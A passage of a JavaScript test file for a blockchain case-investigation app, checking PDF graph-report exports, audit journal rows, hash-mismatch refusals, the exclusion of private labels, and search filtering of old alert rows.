    db.personalLabels.push({ id: checkId, owner_id: 'alice', chain: 'tron', address, active: true, category: 'TRAP-CATEGORY', label: 'TRAP-LABEL',
      reason: 'TRAP-NOTE', source: 'https://trap.example/TRAP-SOURCE', list_name: 'TRAP-LIST', updated_at: stamp });
  }
  const composition = { title: 'Отчёт по цепочке', conclusion: 'Средства прошли через сервис.', nodes: 'visible', notes: true, transfers: true };
  assert.equal((await change(1, { graphReport: composition })).status, 200);
  const rows = db.journal.length;
  assert.deepEqual(db.journal.map(row => row.action), ['case.version', 'case.version'], 'each saved version has its journal row');
  // Refusals write no row: another owner, a POST, an unknown format, no session.
  assert.equal((await get(2, { owner: 'bob' })).status, 404);
  assert.equal((await get(2, { method: 'POST' })).status, 405);
  assert.equal((await get(2, { format: 'graph-svg' })).status, 400);
  assert.equal((await get(2, { owner: null })).status, 401);
  assert.equal(db.journal.length, rows, 'a refused export writes no row');

  const response = await get(2);
  assert.equal(response.status, 200);
  assert.equal(response.headers.get('content-type'), 'application/pdf');
  assert.equal(response.headers.get('cache-control'), 'private, no-store');
  assert.equal(response.headers.get('content-disposition'), `attachment; filename="nexus-graph-report-${id}-v2.pdf"`);
  const bytes = Buffer.from(await response.arrayBuffer());
  assert.equal(bytes.subarray(0, 5).toString(), '%PDF-');
  const stored = db.versions.find(row => row.case_id === id && row.version === 2);
  // The journal row comes after the build and holds the SHA-256 of the file given out (review F5).
  assert.equal(db.journal.length, rows + 1);
  assert.equal(db.journal.at(-1).action, 'case.export');
  assert.deepEqual(JSON.parse(db.journal.at(-1).detail), { version: 2, format: 'graph-pdf', lang: 'ru', sha256: stored.sha256, fileSha256: sha(bytes) });
  for (const value of ['Рабочий документ автора. Это не публичный отчёт Nexus и не юридическое заключение.', 'Nexus. Отчёт по графу', 'Отчёт по цепочке',
    'Версия 2', stored.sha256, 'Средства прошли через сервис.', 'Решение по кейсу', 'Состояние · В работе']) assert.ok(text().includes(value), value);
  assert.doesNotMatch(text(), /TRAP/);

  // A version saved before C1 with personal matches inside: they are cut before anything is drawn.
  stored.document.deepChecks = [{ id: deskUuid(40), chain: 'tron', address: tron, generatedAt: stamp, complete: true, score: 0, verdict: 'clean', flags: [],
    counterparties: [], evidence: [], personalMatches: [{ listId: 'TRAP-LIST', address: party, label: 'TRAP-LABEL', category: 'TRAP-CATEGORY', reason: 'TRAP-NOTE' }] }];
  stored.sha256 = sha256(jsonbText(stored.document));
  assert.equal((await get(2)).status, 200);
  assert.doesNotMatch(text(), /TRAP/);

  // A failed build writes no row and gives no file.
  const before = db.journal.length;
  failing = true;
  assert.equal((await get(2)).status, 503);
  failing = false;
  assert.equal(db.journal.length, before, 'a failed build writes no row');

  // A version whose text no longer gives its stored sum: an evidence.mismatch row and no file (TA-7, C-23).
  const original = structuredClone(stored.document);
  stored.document.graphReport.conclusion = 'Changed under the sum';
  const refused = await get(2);
  assert.equal(refused.status, 409);
  assert.deepEqual(await refused.json(), { error: 'evidence_mismatch' });
  assert.equal(db.journal.at(-1).action, 'evidence.mismatch');
  assert.equal(JSON.parse(db.journal.at(-1).detail).format, 'graph-pdf');
  stored.document = original;

  // The first version, in English: the PDF names its own version and has the default composition.
  assert.equal((await get(1, { lang: 'en' })).status, 200);
  for (const value of ["Author's working document. This is not a public Nexus report and not a legal opinion.", 'Version 1', 'Desk',
    'No conclusion recorded.']) assert.ok(text().includes(value), value);
});

test('until the old alert tables go (20261217070200), search and the address history leave out the old alert rows they cannot open (release order)', async () => {
  const caseRow = { kind: 'case', id, version: 2, chain: null, title: 'Audit', subject: null, observed_at: stamp, deep_check_id: null };
  const db = mockDatabase({ workspaceRows: [{ ...caseRow, kind: 'alert', id: checkId }, caseRow] });
  const app = loadApp(db, {});
  const search = await app.workspaceSearch.GET(new Request(`http://fixture.test/api/workspace-search?${new URLSearchParams({ q: tron })}`,
    { headers: { Authorization: 'alice' } }));
  assert.equal(search.status, 200);
  const { results, more } = await search.json();
  assert.deepEqual(results.map(row => [row.kind, row.id]), [['case', id]], 'the old search answers kind alert: it is left out');
  assert.equal(more, false);
  for (const row of results) assert.ok(app.workspaceLinks.workspaceResultPath(row, { kind: 'address', query: tron }).startsWith('/cases/'));

  db.mentions.push({ owner_id: 'alice', chain: 'tron', address: tron, source_type: 'alert', source_id: checkId, version: 1, role: 'monitored', tx_id: '', seen_at: stamp });
  db.mentions.push({ owner_id: 'alice', chain: 'tron', address: tron, source_type: 'case', source_id: id, version: 2, role: 'path_node', tx_id: 'd'.repeat(64), seen_at: stamp });
  const history = await app.addressHistory.GET(new Request(`https://wallet.example/api/address-history?${new URLSearchParams({ address: tron, page: '0' })}`,
    { headers: { authorization: 'alice' } }));
  assert.equal(history.status, 200);
  assert.deepEqual((await history.json()).mentions.map(row => row.source_type), ['case'], 'an old alert row is not a place this page opens');
});
